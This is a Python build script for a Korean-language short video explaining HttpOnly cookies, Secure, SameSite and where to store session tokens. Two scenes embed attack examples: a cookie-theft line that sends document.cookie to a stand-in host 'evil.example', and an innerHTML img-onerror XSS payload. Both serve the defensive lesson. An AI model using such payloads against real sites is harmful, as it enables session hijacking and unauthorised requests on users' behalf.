"""Builds assets/narration.mp3, index.html and examples.txt from vo.json (run gen_vo.py first).
Shared steps live in ../tools/nodeshorts.py (node + headless Chrome) on top of ../tools/javashorts.py
(screen, captions); this file holds only this video's scenes."""
import os, sys, html, re
sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "tools"))
import nodeshorts as N
N.load(speed=1.2)
from nodeshorts import *
# One example through the whole video: the server gives a login cookie sid=abc123 (member '민지')
# and theme=dark; /me answers '민지님 안녕하세요' when sid=abc123 comes along.
# Browser examples run in headless Chrome (webrun).

BRAND = "HttpOnly <em>쿠키</em> 정리"

EXEC = ["HttpOnly = JS에서\n쿠키를 숨기는 속성",
        "요청엔 그대로 실리고,\n서버만 붙일 수 있다",
        "XSS 자체는 못 막는다\n→ 다른 방어와 함께",
        "Secure · SameSite와\n같이 붙인다"]
EXEC_SAID = ["에이치티티피", "요청에는", "엑스에스에스", "시큐어"]
EXEC_END = "구독과"

def out_box(cls="term"):
    lines = LAST["out"].rstrip("\n").split("\n")
    body = "".join(f'<div class="ok">{html.escape(l)}</div>' for l in lines)
    return f'<div class="{cls}"><i>브라우저 콘솔</i>{body}</div>'

def hook_scene():
    return ('<div class="hook">'
            '<div class="pill in">CS · 웹 보안</div>'
            '<h1 class="big in">HttpOnly<br/><em>쿠키</em></h1>'
            '<p class="desc in">JS로는 <b>못 읽고</b>, HTTP 요청에만 실린다'
            '<small>document.cookie 같은 HTTP 외 API에서 숨긴다</small></p>'
            '<div class="code in"><span class="hdr">Set-Cookie: sid=abc123; <em>HttpOnly</em></span></div>'
            '<p class="src in">IETF RFC 6265 · 처음은 2002년 무렵 IE6 SP1 (OWASP)</p>'
            "</div>")

SV_TOP = ["const http = require('http');",
          "const fs = require('fs');",
          "http.createServer((req, res) => {",
          "  if (req.url === '/me')",
          "    return res.end(",
          "      req.headers.cookie",
          "        ?.includes('sid=abc123')",
          "        ? '민지님 안녕하세요'",
          "        : '누구세요?');",
          "  res.setHeader('Set-Cookie', ["]
SV_SID0 = ["    'sid=abc123',"]
SV_SID = ["    'sid=abc123; HttpOnly',"]
SV_END = ["    'theme=dark']);",
          "  res.end(fs.readFileSync(",
          "    'index.html'));",
          "}).listen(3000);"]
SERVER0, SERVER = SV_TOP + SV_SID0 + SV_END, SV_TOP + SV_SID + SV_END
PG_TOP = ['<!doctype html>', '<meta charset="utf-8">', '<script type="module">']
PG_END = ["</script>"]
READ = ["console.log(document.cookie);"]

# --- STEP 1: a plain cookie is readable from JS ---
def problem_scene():
    block = webrun("problem", {"server.js": SERVER0, "index.html": PG_TOP + READ + PG_END},
                   "sid=abc123; theme=dark\n", mark={"server.js": (9, 10, 11), "index.html": (3,)})
    return (head("STEP 1 · 문제", "JS가 다 읽는다", "로그인 쿠키(<b>sid</b>)까지 <b>그대로</b> 보인다")
            + block
            + '<div class="duo in">' + out_box()
            + '<div class="warn"><b>세션 ID</b>가<br/>보인다</div></div>')

# --- STEP 1: what XSS does with it ---
STEAL = ["// 공격자가 끼워 넣은 스크립트",
         "new Image().src =",
         "  'https://evil.example/?c='",
         "  + document.cookie;"]

def xss_scene():
    block = jsshow("xss", STEAL, mark=(3,))
    return (head("STEP 1 · XSS라면", "쿠키를 훔쳐 간다", "<b>XSS</b>: 남이 끼워 넣은 스크립트가 내 페이지에서 실행")
            + lab("보여 주기만 · 실행하지 않음") + block
            + '<div class="flow3 in"><div>내 페이지<small>document.cookie</small></div><span>→</span>'
              '<div class="bad">공격자 서버<small>sid=abc123</small></div></div>'
            + '<div class="warn in">훔친 세션 ID로<br/><b>로그인한 척</b>할 수 있다</div>')

# --- STEP 2: add HttpOnly ---
def set_scene():
    block = webrun("set", {"server.js": SV_SID}, "theme=dark\n",
                   pre={"server.js": SV_TOP}, hidden={"server.js": SV_END},
                   mark={"server.js": (0,)}, extra={"index.html": PG_TOP + READ + PG_END})
    return (head("STEP 2 · 붙이기", "HttpOnly 한 단어", "서버의 <b>Set-Cookie</b>에 붙인다")
            + lab("server.js · 이 줄만 바꿈 (index.html은 앞 장면 그대로)") + block
            + '<div class="duo in">' + out_box()
            + '<div class="note"><b>sid</b>가<br/>안 보인다</div></div>')

# --- STEP 2: still sent with requests ---
SENT = READ + ["const r = await fetch('/me');", "console.log(await r.text());"]

def sent_scene():
    block = webrun("sent", {"index.html": PG_TOP + SENT + PG_END}, "theme=dark\n민지님 안녕하세요\n",
                   mark={"index.html": (4, 5)}, extra={"server.js": SERVER})
    return (head("STEP 2 · 요청엔", "그래도 실린다", "JS에서만 숨기고 <b>요청엔 그대로</b>")
            + lab("index.html · server.js는 HttpOnly를 붙인 그대로") + block
            + '<div class="duo in">' + out_box()
            + '<div class="note">서버는<br/><b>sid</b>를 받았다</div></div>')

# --- STEP 3: JS cannot make or overwrite one ---
JSSET = ["document.cookie =",
         "  'token=xyz; HttpOnly';",
         "document.cookie = 'sid=hacked';",
         "console.log(document.cookie);",
         "const r = await fetch('/me');",
         "console.log(await r.text());"]

def jsset_scene():
    block = webrun("jsset", {"index.html": PG_TOP + JSSET + PG_END}, "theme=dark\n민지님 안녕하세요\n",
                   mark={"index.html": (3, 4, 5)}, extra={"server.js": SERVER})
    return (head("STEP 3 · 서버만", "JS로는 못 만든다", "HttpOnly 쿠키는 <b>만들 수도, 덮어쓸 수도</b> 없다")
            + lab("index.html · server.js는 그대로") + block
            + '<div class="duo in">' + out_box()
            + '<div class="note">token · sid=hacked<br/><b>둘 다 무시</b></div></div>')

# --- STEP 4: XSS still works ---
LIMIT = ['<!doctype html>', '<meta charset="utf-8">', '<div id="box"></div>', '<script type="module">',
         "// 끼워 넣은 댓글(XSS)",
         "box.innerHTML = '<img src=x '",
         "  + 'onerror=\"fetch(`/me`)'",
         "  + '.then(r => r.text())'",
         "  + '.then(console.log)\">';",
         "</script>"]

def limit_scene():
    block = webrun("limit", {"index.html": LIMIT}, "민지님 안녕하세요\n",
                   mark={"index.html": (6, 7, 8)}, extra={"server.js": SERVER})
    return (head("STEP 4 · 한계", "XSS는 못 막는다", "값은 못 훔쳐도 <b>사용자 대신 요청</b>은 된다")
            + lab("index.html · server.js는 HttpOnly 그대로") + block
            + '<div class="duo in">' + out_box()
            + '<div class="warn">쿠키가<br/><b>자동으로 실림</b></div></div>'
            + '<div class="note in">XSS 방어(출력 이스케이프 · CSP)와 <b>함께</b> 쓴다</div>')

# --- STEP 4: OWASP's set of attributes ---
COMBO = ["res.setHeader('Set-Cookie',",
         "  '__Host-sid=abc123; Path=/;'",
         "  + ' Secure; HttpOnly;'",
         "  + ' SameSite=Strict');"]

def combo_scene():
    block = jsshow("combo", COMBO, mark=(1, 2, 3))
    rows = [("Secure", "HTTPS 요청에만"),
            ("HttpOnly", "JS에서 숨김"),
            ("SameSite=Strict", "다른 사이트에서 시작된\n요청엔 안 실림"),
            ("__Host-", "Secure · Path=/ · Domain 없음\n→ 이 호스트로만")]
    items = "".join(f'<div class="at"><code>{a}</code><span>{html.escape(t)}</span></div>' for a, t in rows)
    return (head("STEP 4 · 함께 쓰기", "OWASP 권장 조합", "세션 쿠키엔 <b>속성을 함께</b>")
            + block + f'<div class="ats in">{items}</div>')

# --- STEP 5: where to keep a login token ---
def store_scene():
    def c(cls, title, items):
        return (f'<div class="card {cls}"><small>{title}</small>'
                + "".join(f"<p>{html.escape(t)}</p>" for t in items) + "</div>")
    return (head("STEP 5 · 저장 위치", "localStorage vs 쿠키", "세션 ID를 <b>웹 스토리지</b>에 두지 않는다 (OWASP)")
            + '<div class="vs pc in">'
            + c("ng", "localStorage", ["JS가 언제든\n읽는다", "XSS 한 번에\n그대로 유출"])
            + c("ok", "HttpOnly 쿠키", ["JS가\n못 읽는다", "요청에 자동으로\n실린다"])
            + "</div>"
            + '<div class="warn in">자동으로 실리니 <b>CSRF 대책</b>도 함께<i>SameSite · CSRF 토큰</i></div>')

scenes = {
 "hook": hook_scene(),
 "problem": problem_scene(),
 "xss": xss_scene(),
 "set": set_scene(),
 "sent": sent_scene(),
 "jsset": jsset_scene(),
 "limit": limit_scene(),
 "combo": combo_scene(),
 "store": store_scene(),
 "outro": '<div class="pill in">정리</div><h2 class="title in">HttpOnly 쿠키</h2><div class="list in">'
    + "".join(f'<div class="row" id="ex{i}"><span class="no">{i}</span><b>{html.escape(c)}</b></div>' for i, c in enumerate(EXEC, 1))
    + '</div><div class="cta in">👍 구독 · 좋아요</div>',
}
PROG = {"problem": 1, "xss": 1, "set": 2, "sent": 2, "jsset": 3, "limit": 4, "combo": 4, "store": 5}

CSS = """
.hook { gap: 40px; }
.hook .desc b { color: var(--orange); }
.hook .desc small { display: block; font-size: 34px; color: var(--mute); margin-top: 10px; }
.hook .code .hdr { font-size: 38px; } .hook .code .hdr em { font-style: normal; color: var(--orange); font-weight: 800; }
.src { font-size: 32px; color: var(--mute); margin: 0; line-height: 1.4; }
.code.sm { line-height: 1.2; font-size: 29px; padding: 10px 24px; }
.duo { display: grid; grid-template-columns: 1fr auto; gap: 22px; align-items: stretch; }
.duo .term, .term { font-size: 36px; line-height: 1.35; padding: 18px 28px 22px; }
.term div { white-space: pre-wrap; word-break: break-all; }
.term .ok { color: var(--green); }
.warn, .note { font-size: 38px; padding: 20px 30px; }
.note i, .warn i { display: block; font-style: normal; font-size: 30px; font-weight: 800; opacity: .8; }
.note b { color: var(--blue); } .warn b { color: var(--red); }
.tlabel { font-size: 30px; margin: 0; }
#sc-problem, #sc-set, #sc-sent, #sc-jsset, #sc-limit { gap: 14px; }
.flow3 { display: grid; grid-template-columns: 1fr auto 1fr; gap: 16px; align-items: center; }
.flow3 div { background: var(--panel); border-radius: 22px; padding: 20px 24px; font-size: 38px; font-weight: 800; }
.flow3 div small { display: block; font-family: var(--mono); font-size: 30px; color: var(--orange); margin-top: 6px; }
.flow3 .bad { color: var(--red); border: 4px solid var(--red); }
.flow3 span { font-size: 56px; color: var(--red); font-weight: 800; }
.ats { display: flex; flex-direction: column; gap: 12px; }
.at { background: var(--panel); border-radius: 20px; padding: 16px 26px; display: grid; grid-template-columns: 330px 1fr; align-items: center; }
.at code { font-size: 36px; color: var(--orange); font-weight: 800; }
.at span { font-size: 34px; font-weight: 700; white-space: pre-wrap; line-height: 1.3; }
.vs.pc .card { gap: 14px; border-top: 10px solid; }
.vs.pc .card small { font-size: 40px; font-weight: 800; }
.vs.pc .card p { margin: 0; font-size: 36px; font-weight: 700; line-height: 1.35; white-space: pre-wrap;
  background: #0b1220; border-radius: 16px; padding: 14px 18px; }
.vs.pc .card.ok { border-color: var(--green); } .vs.pc .card.ok small { color: var(--green); }
.vs.pc .card.ng { border-color: var(--red); } .vs.pc .card.ng small { color: var(--red); }
#sc-outro .row b { font-family: var(--font); font-weight: 800; white-space: pre-wrap; }
"""

N.build(scenes, PROG, BRAND, CSS, outro=(EXEC, EXEC_SAID, EXEC_END))

style = re.search(r"<style>.*?</style>", open("index.html").read(), re.S).group(0)
THUMB_CSS = """<style>
.thumb { position: absolute; inset: 0 0 300px; display: flex; flex-direction: column; justify-content: center;
  gap: 56px; padding: 0 80px; }
.thumb .pill { font-size: 52px; padding: 16px 40px; }
.thumb .big { font-size: 190px; line-height: 1.08; }
.thumb .sub { font-size: 64px; }
.thumb .sub b { color: var(--orange); }
.thumb .pay { font-family: var(--mono); font-size: 46px; font-weight: 800; background: var(--panel); border-radius: 24px;
  padding: 24px 36px; color: var(--ink); border-left: 12px solid var(--orange); }
.thumb .pay em { font-style: normal; color: var(--orange); }
</style>"""
open("thumbnail.html", "w").write(f'''<!doctype html>
<html lang="ko"><head><meta charset="UTF-8" /><meta name="viewport" content="width=1080, height=1920" />
{style}
{THUMB_CSS}
</head><body><div id="root">
  <div class="brand"><b>{BRAND}</b></div>
  <div class="thumb">
    <div class="pill">CS · 웹 보안</div>
    <h1 class="big">HttpOnly<br/><em>쿠키</em></h1>
    <p class="sub">JS는 <b>못 읽고</b>, 요청엔 실린다</p>
    <div class="pay">sid=abc123; <em>HttpOnly</em></div>
  </div>
</div></body></html>
''')
